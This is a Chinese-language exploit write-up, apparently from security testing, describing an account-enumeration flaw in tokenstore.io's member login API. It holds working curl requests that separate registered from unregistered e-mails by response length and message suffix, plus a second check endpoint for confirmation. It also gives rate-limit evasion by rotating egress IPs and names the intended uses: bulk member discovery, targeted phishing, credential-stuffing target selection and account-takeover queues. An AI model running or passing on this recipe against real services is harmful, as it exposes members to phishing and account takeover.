# tokenstore.io 会员登录接口失败响应长度差分 → 账号枚举 oracle

## 前置条件
- 无需任何身份 / Token / Cookie，只需格式合法的邮箱作探针。
- 一个**自有已注册**会员邮箱（阳性基线）；若干格式合法但从未注册的地址（阴性基线）。
- 固定同一出口 IP。同一出口约 5~8 次后触发 429，需轮换出口，且每次用 `api.ipify.org` 自证出口已变。
- 直连 api.tokenstore.io，带 `Origin: https://www.tokenstore.io`。

## 三态定性（缺一不可）
```bash
API=https://api.tokenstore.io

# A) 阳性：自有已注册邮箱 + 任意错误口令
curl -sk -m 45 --noproxy '*' -X POST "$API/v1/authentications/members" \
  -H 'Content-Type: application/json' -H 'Origin: https://www.tokenstore.io' \
  --data '{"email":"<已注册自有邮箱>","password":"<任意错误口令>"}' \
  -w ' [%{http_code}|%{size_download}]\n'
# → HTTP 401  size=166
#   {"status":401,"message":"E-mail or password wrong. -","translations":{...},"identifier":0}

# B) 阴性：格式合法但从未注册（同口令，仅换 email）
# → HTTP 401  size=168
#   {"status":401,"message":"E-mail or password wrong. =.","translations":{...},"identifier":0}

# C) 第三态：参数缺失
#   --data '{}'  →  HTTP 406  size=182  {"status":406,"message":"Please send a valid e-mail address."}
```

## 独立第二 oracle 交叉验证（排除「长度与注册态无关」）
```bash
curl -sk --noproxy '*' -X POST "$API/v1/authentications/members/register/_check" \
  -H 'Content-Type: application/json' \
  --data '{"email":"<候选邮箱>"}' -w ' [%{http_code}]\n'
# 409 + 空 body = 已注册；200 + 空 body = 可用
```

## 判据（四条同时成立）
1. 同一邮箱重复请求稳定复现同一长度：本轮已注册恒 166、未注册恒 168，5 组样本零抖动。
2. `register/_check` 的 409/200 与 166/168 对同一批邮箱结论**逐个一致**。
3. 第三态 406|182B 可区分「参数没传」，证明不是统一错误页/统一兜底。
4. 机制判读（inferred）：`用户不存在` 与 `密码错误` 走不同 code path，却共用同一 i18n key，仅尾部占位符不同（"-" vs "=."），属开发期调试残留未清理。

## 用途与影响边界
- 零凭据批量判定任意邮箱是否为本站会员；可与「订单号 → 归属邮箱」类信息（如 DSN 反查）串成完整情报链，支撑定向钓鱼、凭据填充目标筛选、找回密码/接管队列。
- 只泄露「是否注册」这一位信息，不泄露口令、余额或任何账户数据。

## 失败时的常见原因
1. 两种情况的长度相同，或同一邮箱反复抖动 → 该判据已修复或受 CDN 改写，收回结论（抖动即不成立）。
2. 429 → 出口被限流；换出口并用 ipify 自证，再**重取** A/B 基线。
3. 401 但 body 被压缩/追加字段导致长度漂移 → 改用 `message` 尾部字符串（"-" vs "=."）作主判据，长度只作辅证。
4. 经代理时响应被改写 → 一律 `curl --noproxy '*'` 直连。